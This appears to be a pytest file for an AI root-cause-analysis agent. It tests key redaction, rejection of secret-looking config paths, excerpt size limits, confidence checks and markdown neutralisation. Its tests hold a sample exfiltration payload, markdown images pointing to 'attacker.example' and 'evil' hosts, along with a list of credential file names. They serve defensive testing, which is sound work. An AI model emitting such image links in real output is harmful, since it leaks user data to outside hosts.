"""Fixes from the final whole-branch review of Phase 3. Each test failed before its fix."""

from __future__ import annotations

import re
from typing import Any

import pytest
from test_rca_engine import (  # type: ignore[import-not-found]
    SAMPLE_REPOS,
    SETTINGS,
    TICKET,
    Scripted,
    engine,
    final,
    good_hypothesis,
    request,
    step,
)

from rca_agent.agent.rca import RCAEngine
from rca_agent.agent.rca_checks import check_report
from rca_agent.agent.rca_markdown import render_markdown
from rca_agent.agent.rca_retrieval import (
    FileStore,
    Retrieval,
    excerpt_range,
    make_excerpts,
)
from rca_agent.agent.redaction import redact, redact_code
from rca_agent.integrations.code_source import (
    CodeSourceError,
    LocalSampleCodeSource,
    is_code_path,
)
from rca_agent.llm import ProviderChain
from rca_agent.models import LLMRCA, CodeCitation, Hypothesis

PEM = (
    "-----BEGIN RSA PRIVATE KEY-----\n"
    + "\n".join("MIIEowIBAAKCAQEA" + "x" * 48 for _ in range(5))
    + "\n-----END RSA PRIVATE KEY-----"
)


# 1. a private key that runs past an excerpt window must not reach the AI ---------------------


def test_a_complete_key_in_a_file_is_masked_line_for_line() -> None:
    store = FileStore()
    store.add("r", "a.py", "main", f'def load():\n    pass\nKEY = """{PEM}"""\nz = 1\n')
    text = store.get("r", "a.py") or ""
    assert "MIIEowIBAAKCAQEA" not in text and "BEGIN RSA" not in text
    assert store.line_count("r", "a.py") == 10  # one line per original line, numbers hold
    assert "z = 1" in text and "def load" in text


def test_pieces_of_a_key_are_masked_even_without_both_ends() -> None:
    window = "\n".join(f"  {n}| " + "MIIEowIBAAKCAQEA" + "x" * 48 for n in range(3, 8))
    masked, count = redact_code(window)
    assert "MIIEowIBAAKCAQEA" not in masked and count >= 5
    header, _ = redact('KEY = """-----BEGIN PRIVATE KEY-----')
    assert "BEGIN PRIVATE KEY" not in header
    # ordinary code is left alone
    plain = "  12| def candidate_ids(matches):\n  13|     return [m.id for m in matches]"
    assert redact_code(plain) == (plain, 0)


# 2. secret-looking config files are not requested --------------------------------------------


@pytest.mark.parametrize(
    "path",
    [
        "k8s/secret.yaml",
        "deploy/service-account.json",
        "firebase-adminsdk-abc12.json",
        "config/prod.secrets.yml",
        "deploy/vault-token.json",
        "config/db_password.yml",
    ],
)
def test_secret_looking_config_files_are_rejected(path: str) -> None:
    assert not is_code_path(path)


@pytest.mark.parametrize(
    "path", ["src/token_utils.py", "config/settings.yaml", "schema/tokenizer.json", "a/tokens.py"]
)
def test_ordinary_files_with_similar_words_are_kept(path: str) -> None:
    assert is_code_path(path)


# 3. one very long line cannot blow the code budget -------------------------------------------


def test_a_single_huge_line_is_cut_to_fit_the_budget() -> None:
    blob = '{"company": ' + '"x", "company": ' * 15000 + "1}"
    excerpts = make_excerpts(blob, {"company": 5}, max_chars=4000)
    assert excerpts and sum(len(e.text) for e in excerpts) <= 4000
    cut = excerpt_range(blob, 0, 0, 4000)
    assert cut is not None and len(cut.text) <= 4000


# 4. "grounded in the trace" cannot be met by echoing the prompt ---------------------------------


def hypothesis_with(trace: list[str]) -> Hypothesis:
    return good_hypothesis(trace_evidence=trace)


async def run_engine(*hyps: Hypothesis) -> Any:
    provider = Scripted("openai", [step(), final(*hyps)])
    return await engine(provider).generate(TICKET, request())


async def test_quoting_the_culprit_block_does_not_count_as_trace_evidence() -> None:
    report = await run_engine(hypothesis_with(["Confidence: medium"]))
    assert report.hypotheses[0].trace_evidence == []
    assert report.confidence == "medium"  # code, but no grounded trace fact


async def test_the_engineers_own_notes_and_the_digest_still_count() -> None:
    report = await run_engine(
        hypothesis_with(["entity_resolution_candidate_ids", "it did not ask which Acme"])
    )
    assert len(report.hypotheses[0].trace_evidence) == 2 and report.confidence == "high"


def test_very_short_trace_facts_are_not_enough() -> None:
    r = Retrieval()
    r.store.add("repo", "a.py", "main", "x = 1\n")
    r.sent[("repo", "a.py")] = [(1, 1)]
    cite = CodeCitation(repo="repo", path="a.py", start_line=1, end_line=1, quote="")
    ai = LLMRCA(
        summary="s",
        root_cause="r",
        hypotheses=[
            Hypothesis(
                title="t",
                explanation="e",
                confidence="high",
                trace_evidence=["ids: [10417"],
                code=[cite],
                commits=[],
            )
        ],
        suggested_fix="f",
        not_proven=[],
        next_checks=[],
    )
    hyps, _, confidence = check_report(ai, r, "ids: [10417, 10417]")
    assert hyps[0].trace_evidence == [] and confidence == "medium"


# 5. a lowered confidence is explained ----------------------------------------------------------


async def test_a_lowered_confidence_is_a_warning() -> None:
    report = await run_engine(hypothesis_with(["Confidence: medium"]))
    assert any("lowered from high to medium" in w for w in report.warnings)


# 6. the headline never claims what could not be checked -----------------------------------------


async def test_without_a_valid_citation_the_root_cause_says_it_is_unproven() -> None:
    bad = CodeCitation(
        repo="ai-supervisor", path="ghost.py", start_line=1, end_line=2, quote="x = 1"
    )
    report = await run_engine(good_hypothesis(code=[bad]))
    assert report.confidence == "low"
    assert report.root_cause.startswith("Not proven")
    assert "candidate_ids reads parent_id." in report.root_cause  # kept, but labelled
    assert report.markdown.count("Not proven") >= 1


# 7. one bad repository does not end the whole RCA ------------------------------------------------


async def test_a_missing_repository_is_skipped_with_a_warning() -> None:
    source = LocalSampleCodeSource(
        SAMPLE_REPOS, project_repo_map={"AI": ["ai-supervisor", "ghost"]}
    )
    provider = Scripted("openai", [step(), final(good_hypothesis())])
    report = await engine(provider, source).generate(TICKET, request())
    assert report.confidence == "high"
    assert any("ghost" in w and "skipped" in w for w in report.warnings)


async def test_when_every_repository_fails_the_error_is_raised() -> None:
    source = LocalSampleCodeSource(SAMPLE_REPOS, project_repo_map={"AI": ["ghost"]})
    with pytest.raises(CodeSourceError, match="ghost"):
        await engine(Scripted("openai", []), source).generate(TICKET, request())


# 9. AI text cannot load an image from a stranger's server --------------------------------------


def test_markdown_from_the_ai_has_no_live_images_or_html() -> None:
    from rca_agent.agent.rca_markdown import neutralise

    evil = "see ![x](https://attacker.example/?d=1) <img src=x> done"
    out = neutralise(evil)
    assert not re.search(r"(?<!\\)!\[", out) and "<img" not in out
    assert "done" in out and "attacker.example" in out  # the text is kept, just inert


async def test_the_jira_markdown_is_neutralised() -> None:
    report = await engine(
        Scripted("openai", [step(), final(good_hypothesis(explanation="![x](https://evil/?d=1)"))])
    ).generate(TICKET, request())
    assert not re.search(r"(?<!\\)!\[", report.markdown)
    assert render_markdown(report) == report.markdown


def test_unused_imports_stay_used() -> None:
    assert RCAEngine and ProviderChain and SETTINGS
